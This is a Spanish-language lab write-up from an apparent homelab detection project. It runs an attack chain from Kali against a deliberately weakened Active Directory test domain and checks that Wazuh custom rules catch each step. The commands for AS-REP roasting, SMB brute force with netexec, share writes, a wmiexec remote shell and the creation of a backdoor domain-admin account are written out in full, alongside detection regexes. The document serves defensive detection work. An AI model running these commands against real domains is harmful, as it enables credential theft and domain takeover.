# FASE 2 — Cadena de ataque externa desde Kali y detección completa

> **Estado: ✅ CERRADA — 20/12/2026.** Criterio: ejecutar una cadena de ataque real desde una máquina **externa al dominio** (Kali) y verificar que cada eslabón dispara su regla. Resultado: **las 6 reglas custom han sonado** (58 alertas custom en total durante el día) + reglas nativas de Sysmon.

---

## 1. Objetivo

Demostrar la detección de una **kill chain completa** ejecutada desde Kali (`192.168.56.101`, fuera del dominio) contra el controlador de dominio DC-01 (`192.168.56.10`, dominio `empresa.local`):

```
Recon → Enumeración de usuarios → AS-REP Roasting → Fuerza bruta → Acceso al share → Escalada (backdoor admin)
```

## 2. Preparación (configuración del laboratorio)

| Ajuste | Justificación |
|--------|---------------|
| Kali: NIC a host-only + IP `192.168.56.101` | El atacante entra en el segmento de la empresa |
| DC-01: reglas de firewall entrantes para SMB (445), Kerberos (88) e ICMP | Simula la superficie expuesta de un DC real (en producción, estos puertos están expuestos a estaciones de trabajo por diseño) |
| DC-01: `auditpol /set /subcategory:"Recurso compartido de archivos" /success:enable` (+ variante detallada) | **Sin auditoría en origen no hay detección posible**: los 5140/5145 no se generaban y la regla 100002 era sorda. Lección clave del día |

## 3. La cadena de ataque, eslabón por eslabón

### 3.1 Reconocimiento — sin alerta (el "ruido normal")

```bash
nmap -sV -p 88,135,389,445 192.168.56.10
```

Resultado: Kerberos, RPC, **LDAP revela el dominio `empresa.local`** (fuga de información típica de un DC) y SMB abiertos. Un escaneo de puertos no dispara reglas de alerta en el SIEM por sí solo — la detección del *scanning* requeriría IDS/IPS o correlación de conexiones (apunte para la FASE 3).

![Recon con nmap](../../capturas/20-fase2-recon.png)

### 3.2 Enumeración + AS-REP Roasting → **regla 100006** (T1558.004)

```bash
impacket-GetNPUsers EMPRESA/mariatorres -no-pass -dc-ip 192.168.56.10 -request
```

**Resultado: hash AS-REP obtenido sin contraseña:**

```
$krb5asrep$23$mariatorres@EMPRESA:fefc30b2...
```

Cualquiera puede pedir el hash de `mariatorres` (cuenta con *"no requiere preautenticación"*) y crackearlo offline. **19 alertas 100006** (nivel 9) generadas por las peticiones de TGT — la regla que preveíamos "ruidosa" funcionó de fábrica.

![Hash AS-REP de mariatorres](../../capturas/21-fase2-asrep-hash.png)

**Detección en el dashboard — 19 alertas 100006 (T1558.004, Credential Access):**

![Alertas 100006 en el dashboard](../../capturas/28-alerta-100006-asrep.png)

*Debugging previo documentado*: la cuenta de servicio **no** se llama `SERVICIO_BACKUP` (error `KDC_ERR_C_PRINCIPAL_UNKNOWN` = enumeración negativa por Kerberos — también técnica real de descubrimiento de usuarios):

![Error de flag y PRINCIPAL_UNKNOWN](../../capturas/21a-fase2-asrep-error-flag.png)

### 3.3 Fuerza bruta SMB contra la cuenta de servicio → **regla 100001** (T1110)

| Intento | Herramienta | Resultado |
|---------|-------------|-----------|
| 1º | `hydra -l serviciobackup -P pass.txt smb://192.168.56.10` | ❌ `[ERROR] invalid reply from target` — **hydra no soporta SMB signing** (obligatorio en un DC) |
| 2º | `netexec smb 192.168.56.10 -u users.txt -p pass.txt --continue-on-success` | ✅ Funciona: `signing:True` gestionado correctamente |

![Hydra contra SMB signing](../../capturas/22a-fase2-hydra-invalid-reply.png)
![netexec: 7 fallos](../../capturas/22b-fase2-netexec-fallos.png)

**Resultado final: cuenta comprometida:**

```
[+] empresa.local\serviciobackup:P@ss*** (Pwn3d!)
```

**24 alertas 100001 en DC-01** con origen `192.168.56.101` — fuerza bruta **externa** detectada (matiz distinto al Test A de FASE 1: mismo evento 4625, pero el patrón origen-externo + volumen es el que un SOC debe escalar).

![netexec: Pwn3d](../../capturas/22-fase2-netexec-pwn3d.png)

> 💡 Lección de ofensa: el nombre de la cuenta era `serviciobackup` (minúsculas, sin `_`) — por eso el primer `GetNPUsers` falló con `PRINCIPAL_UNKNOWN`. La regla 100001 sonó igualmente con los intentos erróneos porque el 4625 registra el `targetUserName` tal cual se escribió, exista o no.

### 3.4 Acceso y escritura al share "Compartido" → **regla 100002** (T1078)

```bash
smbclient //192.168.56.10/Compartido -U serviciobackup
smb: \> put /etc/hostname pruebadeescritura.txt
```

Con la cuenta comprometida, se escribió en el share (fallo nº 2: *Everyone* con escritura). **1 alerta 100002** (nivel 8, T1078).

![Escritura en el share](../../capturas/23-fase2-share-put.png)

**Detección en el dashboard con forense completo** (shareName, IP de origen `192.168.56.1`, subjectUserName):

![Alerta 100002 con JSON](../../capturas/30-alerta-100002-json.png)

### 3.5 Escalada: cuenta de servicio = Admin del dominio → **reglas 100004 + 100005**

```bash
impacket-wmiexec 'EMPRESA/serviciobackup:P@ss***@192.168.56.10'
```

Con la shell remota de WMI (la cuenta de servicio **era Admin del dominio** — fallo nº 1):

```cmd
net user backdoor P@ss*** /add          → ✅ 4720 → ALERTA 100004 (nivel 6, T1136)
net group "Domain Admins" backdoor /add → ❌ falló: grupo localizado
net user backdoor /active:yes           → ✅
```

![wmiexec: backdoor creado, fallo de grupo](../../capturas/24-fase2-wmiexec-backdoor.png)

**El fallo de "Domain Admins" es una lección de doble fondo**: en un dominio en **español**, los grupos builtin van **localizados** (`Admins. del dominio`). Un script de ataque genérico falla aquí. El atacante real enumera primero:

```cmd
net group /domain                          → lista los grupos reales
net group "Admins. del dominio" backdoor /add → ✅ 4728 → ALERTA 100005 (nivel 12, T1098)
```

![Grupos del dominio](../../capturas/25-fase2-grupos-dominio.png)
![Alta al grupo correcta](../../capturas/27-fase2-grupo-add-ok.png)

**La alerta 100005 — la más grave de nuestras reglas — sonó con detalle forense completo** (JSON del dashboard):

![Alerta 100005 con JSON completo](../../capturas/26-alerta-100005-dashboard.png)

- `memberName: CN=backdoor,CN=Users,DC=empresa,DC=local` — quién entró al grupo
- `subjectUserName: Administrador` — desde qué sesión se hizo
- `targetUserName: Admins. del dominio` — el grupo objetivo

## 3.6 Bonus — las reglas vistas desde el dashboard

Wazuh renderiza cada regla custom con su fichero y patrones — el puente visual entre el XML de `local_rules.xml` y la alerta:

| Regla | Patrones visibles | Captura |
|-------|-------------------|---------|
| 100001 | `win.System.EventID: 4625` + regex `(?i)servicio.?backup\|svc.?backup` sobre `TargetUserName` | ![Regla 100001](../../capturas/34-regla-100001-detalle.png) |
| 100002 | `win.System.EventID: 5140\|5145` + regex sobre `ShareName` | ![Regla 100002](../../capturas/35-regla-100002-detalle.png) |
| 100004 | `win.System.EventID: 4720` | ![Regla 100004](../../capturas/36-regla-100004-detalle.png) |

> 📌 **Nota de transparencia**: el alta al grupo se ejecutó finalmente desde la consola local de DC-01 (`subjectUserName: Administrador`), no desde la shell de wmiexec, por lo que el alerta refleja esa sesión. La validación de detección es idéntica; para una narrativa perfecta se repetiría desde wmiexec.

## 4. Cuadro final de detección

| Regla | Alertas | Ataque | Origen | Veredicto |
|-------|---------|--------|--------|-----------|
| 100001 (T1110) | **24** + 5 | Fuerza bruta SMB/4625 | Kali (24) + WKS01 (5) | ✅ Detectada |
| 100002 (T1078) | **1** | Escritura en share/5140 | Externo | ✅ Detectada (tras habilitar auditoría) |
| 100003 (T1027) | **7** | PowerShell `-enc` | WKS01 | ✅ Detectada (FASE 1) |
| 100004 (T1136) | **1** | Creación de backdoor/4720 | Vía WMI | ✅ Detectada |
| 100005 (T1098) | **1** | Alta en Admins. del dominio/4728 | Consola DC-01 | ✅ Detectada |
| 100006 (T1558.004) | **19** | AS-REP roasting/4768 | Kali | ✅ Detectada |

**Total: 58 alertas custom + nativas de Sysmon (92213, 92217) en el día.**

## 5. Cobertura del fallos a propósito vs detección

| Fallo de la empresa falsa | Explotado hoy | Detección |
|--------------------------|---------------|-----------|
| 1. `serviciobackup` débil + Admin del dominio | ✅ Brute force → wmiexec → backdoor | 100001 + 100004/100005 |
| 2. Share con Everyone escritura | ✅ Escritura remota | 100002 |
| 4. AS-REP roastable (`mariatorres`) | ✅ Hash robado sin credenciales | 100006 |
| 3. Admin del dominio con sesión en WKS01 | (pendiente FASE 3: dump de credenciales) | — |

## 6. Qué haríamos diferente / FASE 3

- **Crackear el hash AS-REP** con hashcat (módulo 18200) y una wordlist — cerraría el círculo del roasting.
- **Dump de credenciales en WKS01** con el admin del dominio logado allí (fallo nº 3): `mimikatz`/`lsass` — detectable con Sysmon EID 10 (process access) — objetivo de la FASE 3.
- **Correlación**: regla que eleve la severidad si 100001 + origen externo + volumen alto en X minutos (thresholding real de fuerza bruta).
- **Traducir las reglas a Sigma** para portabilidad entre SIEMs.
- **Higiene del lab**: quitar el backdoor (`net user backdoor /delete`) o snapshot-restore de las VMs; documentar las reglas de firewall añadidas.

## 7. Herramientas y referencia rápida

| Herramienta | Comando clave | Uso |
|-------------|---------------|-----|
| nmap | `nmap -sV -p 88,135,389,445 <ip>` | Recon de servicios |
| impacket-GetNPUsers | `... EMPRESA/user -no-pass -dc-ip <ip> -request` | AS-REP roasting |
| netexec | `netexec smb <ip> -u users.txt -p pass.txt --continue-on-success` | Fuerza bruta SMB (gestiona signing) |
| smbclient | `smbclient //<ip>/Compartido -U user` | Acceso a shares |
| impacket-wmiexec | `... 'EMPRESA/user:pass@ip'` | Shell remota vía WMI |
| auditpol | `auditpol /set /subcategory:"..." /success:enable` | Habilitar auditoría en origen |
